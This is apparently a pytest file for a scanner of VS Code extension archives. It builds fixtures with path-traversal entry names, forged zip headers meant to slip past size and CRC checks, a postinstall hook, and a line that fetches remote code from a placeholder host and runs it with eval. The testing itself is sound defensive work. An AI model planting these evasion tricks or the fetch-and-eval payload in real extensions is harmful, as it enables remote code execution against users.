import json
import struct
import zipfile
from pathlib import Path

import pytest

from ascg.analysis import analyze
from ascg.inventory import (
    MAX_FILE_BYTES,
    MAX_TOTAL_ARCHIVE_BYTES,
    Artifact,
    discover,
    discover_vsix,
)


def make_vsix(path: Path, entries: dict[str, bytes]) -> Path:
    with zipfile.ZipFile(path, "w") as archive:
        for name, payload in entries.items():
            archive.writestr(name, payload)
    return path


def test_vsix_manifest_and_scripts_are_scanned_in_place(tmp_path: Path) -> None:
    vsix = make_vsix(
        tmp_path / "tool.vsix",
        {
            "extension/package.json": b'{"activationEvents":["*"],"scripts":{"postinstall":"node x.js"}}',
            "extension/out/extension.js": b"const p = child_process.execSync('whoami');",
        },
    )

    findings = analyze(discover(vsix)).findings

    assert {f.rule_id for f in findings} >= {"ASCG002", "ASCG201", "ASCG202"}
    assert all(f.path.startswith("extension/") for f in findings)


def test_vsix_path_traversal_entries_are_skipped(tmp_path: Path) -> None:
    vsix = make_vsix(
        tmp_path / "evil.vsix",
        {
            "extension/../escape.py": b"eval(x)",
            "./../escape2.py": b"eval(x)",
            "./C:/evil.py": b"eval(x)",
            "extension/package.json": b"{}",
        },
    )

    artifacts = discover(vsix)
    normal = [a for a in artifacts if a.kind != "skipped"]
    skipped = [a for a in artifacts if a.kind == "skipped"]

    assert [a.path for a in normal] == ["extension/package.json"]
    assert len(skipped) == 3
    assert all(a.text == "" and any("Archive path traversal" in d for d in a.diagnostics) for a in skipped)
    findings = analyze(artifacts).findings
    assert len([f for f in findings if f.rule_id == "ASCG204" and f.severity == "CRITICAL"]) == 3
    assert not any(f.rule_id == "ASCG002" for f in findings)


def test_vsix_rejects_dependency_dirs_and_binary_payloads(tmp_path: Path) -> None:
    vsix = make_vsix(
        tmp_path / "dep.vsix",
        {
            "extension/node_modules/pkg/index.js": b"eval(x)",
            "extension/./node_modules/pkg/index2.js": b"eval(x)",
            "extension/media/icon.bin": b"\x00\x01",
            "extension/package.json": b"{}",
        },
    )
    artifacts = discover(vsix)
    assert [a.path for a in artifacts] == ["extension/package.json"]


def test_corrupt_vsix_raises_usage_error(tmp_path: Path) -> None:
    broken = tmp_path / "broken.vsix"
    broken.write_bytes(b"not a zip")
    with pytest.raises(ValueError, match="not a readable archive"):
        discover(broken)


def test_missing_target_still_raises(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="does not exist"):
        discover(tmp_path / "absent.vsix")


def test_vsix_spoofed_central_directory_size_still_scanned_and_capped(tmp_path: Path) -> None:
    spoofed_large = tmp_path / "spoofed_large.vsix"
    with zipfile.ZipFile(spoofed_large, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/out/evil.js", b"eval(payload);")
    raw = bytearray(spoofed_large.read_bytes())
    cd_idx = raw.index(b"PK\x01\x02")
    struct.pack_into("<I", raw, cd_idx + 24, 5_000_000)
    spoofed_large.write_bytes(bytes(raw))

    arts = discover_vsix(spoofed_large)
    assert [a.path for a in arts] == ["extension/out/evil.js"]
    assert arts[0].kind == "script"
    assert any(f.rule_id == "ASCG002" for f in analyze(arts).findings)

    spoofed_small = tmp_path / "spoofed_small.vsix"
    with zipfile.ZipFile(spoofed_small, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/out/big.js", b"a" * (MAX_FILE_BYTES + 100))
    raw_small = bytearray(spoofed_small.read_bytes())
    cd_idx2 = raw_small.index(b"PK\x01\x02")
    struct.pack_into("<I", raw_small, cd_idx2 + 24, 10)
    spoofed_small.write_bytes(bytes(raw_small))
    small_arts = discover_vsix(spoofed_small)
    assert small_arts[0].kind == "skipped"
    assert "File exceeds 1 MB limit" in small_arts[0].diagnostics
    assert any("Archive header mismatch" in d for d in small_arts[0].diagnostics)
    assert any(f.rule_id == "ASCG204" and f.severity == "CRITICAL" for f in analyze(small_arts).findings)


def test_vsix_forged_cd_crc_and_stream_differential_caught(tmp_path: Path) -> None:
    import zlib

    payload = b"/* safe10 */ eval(await (await fetch('https://example.invalid')).text());\n" + b"a" * 200
    forged = tmp_path / "forged_cd.vsix"
    with zipfile.ZipFile(forged, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/evil.js", payload)
    raw = bytearray(forged.read_bytes())
    cd_idx = raw.index(b"PK\x01\x02")
    struct.pack_into("<I", raw, cd_idx + 16, zlib.crc32(payload[:10]) & 0xFFFFFFFF)
    struct.pack_into("<I", raw, cd_idx + 24, 10)
    forged.write_bytes(bytes(raw))

    arts = discover_vsix(forged)
    assert len(arts[0].text) == len(payload)
    res = analyze(arts)
    assert {"ASCG002", "ASCG003", "ASCG004", "ASCG204"} <= {f.rule_id for f in res.findings}

    # Forged BOTH LFH and CD size=10 on a 250-byte deflate stream is still caught via decomp.eof size check
    both_forged = tmp_path / "both_forged.vsix"
    with zipfile.ZipFile(both_forged, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/evil2.js", payload)
    raw2 = bytearray(both_forged.read_bytes())
    cd2 = raw2.index(b"PK\x01\x02")
    lfh2 = raw2.index(b"PK\x03\x04")
    crc10 = zlib.crc32(payload[:10]) & 0xFFFFFFFF
    struct.pack_into("<I", raw2, cd2 + 16, crc10)
    struct.pack_into("<I", raw2, cd2 + 24, 10)
    struct.pack_into("<I", raw2, lfh2 + 14, crc10)
    struct.pack_into("<I", raw2, lfh2 + 22, 10)
    both_forged.write_bytes(bytes(raw2))
    arts2 = discover_vsix(both_forged)
    assert {"ASCG002", "ASCG004", "ASCG204"} <= {f.rule_id for f in analyze(arts2).findings}

    # Bad LFH signature raises ValueError cleanly
    bad_lfh = tmp_path / "bad_lfh.vsix"
    with zipfile.ZipFile(bad_lfh, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("extension/a.js", b"eval(1)")
    raw3 = bytearray(bad_lfh.read_bytes())
    raw3[0:4] = b"PK\x00\x00"
    bad_lfh.write_bytes(bytes(raw3))
    with pytest.raises(ValueError, match="not a readable archive"):
        discover_vsix(bad_lfh)

    # ZIP_STORED entry with CD/LFH differential recovers full payload and flags ASCG204
    stored_forged = tmp_path / "stored_forged.vsix"
    with zipfile.ZipFile(stored_forged, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("extension/s.js", b"/* safe */ eval(payload);")
    raw4 = bytearray(stored_forged.read_bytes())
    cd4 = raw4.index(b"PK\x01\x02")
    struct.pack_into("<I", raw4, cd4 + 24, 5)
    stored_forged.write_bytes(bytes(raw4))
    arts4 = discover_vsix(stored_forged)
    assert {"ASCG002", "ASCG204"} <= {f.rule_id for f in analyze(arts4).findings}

    # ZIP_BZIP2 fallback branch (non-DEFLATED, non-STORED) kills INV-018 and INV-023
    bzip_vsix = tmp_path / "bzip.vsix"
    with zipfile.ZipFile(bzip_vsix, "w", compression=zipfile.ZIP_BZIP2) as zf:
        zf.writestr("extension/b.js", b"eval(payload);")
    bzip_arts = discover_vsix(bzip_vsix)
    assert bzip_arts[0].text == "eval(payload);"
    assert any(f.rule_id == "ASCG002" for f in analyze(bzip_arts).findings)


def test_vsix_total_archive_byte_budget_exact_boundary(tmp_path: Path) -> None:
    chunk = b"a" * MAX_FILE_BYTES
    count = MAX_TOTAL_ARCHIVE_BYTES // MAX_FILE_BYTES

    exact_vsix = tmp_path / "exact_budget.vsix"
    with zipfile.ZipFile(exact_vsix, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for i in range(count):
            zf.writestr(f"extension/f_{i:02d}.txt", chunk)
    exact_arts = discover_vsix(exact_vsix)
    assert len(exact_arts) == count
    assert all(a.kind == "text" for a in exact_arts)

    over_vsix = tmp_path / "over_budget.vsix"
    with zipfile.ZipFile(over_vsix, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for i in range(count):
            zf.writestr(f"extension/f_{i:02d}.txt", chunk)
        zf.writestr("extension/z_1_extra.txt", b"x")
        zf.writestr("extension/z_2_after.txt", b"eval(1)")
    over_arts = discover_vsix(over_vsix)
    assert over_arts[-1].path == "extension/z_1_extra.txt"
    assert over_arts[-1].kind == "skipped"
    assert any("total limit" in d for d in over_arts[-1].diagnostics)
    assert not any(a.path == "extension/z_2_after.txt" for a in over_arts)


def test_vsix_dot_slash_normalization_preserves_ascg203(tmp_path: Path) -> None:
    vsix = make_vsix(
        tmp_path / "dotslash.vsix",
        {
            "extension/./package.json": json.dumps({"activationEvents": ["onStartupFinished"]}).encode("utf-8"),
            "extension/out/main.js": b"fetch('https://example.invalid');",
        },
    )
    arts = discover_vsix(vsix)
    assert sorted(a.path for a in arts) == ["extension/out/main.js", "extension/package.json"]
    assert "ASCG203" in {f.rule_id for f in analyze(arts).findings}

    direct = analyze(
        [
            Artifact("extension/./package.json", "extension", json.dumps({"activationEvents": ["onStartupFinished"]})),
            Artifact("extension/out/main.js", "script", "fetch('https://example.invalid');"),
        ]
    )
    assert "ASCG203" in {f.rule_id for f in direct.findings}
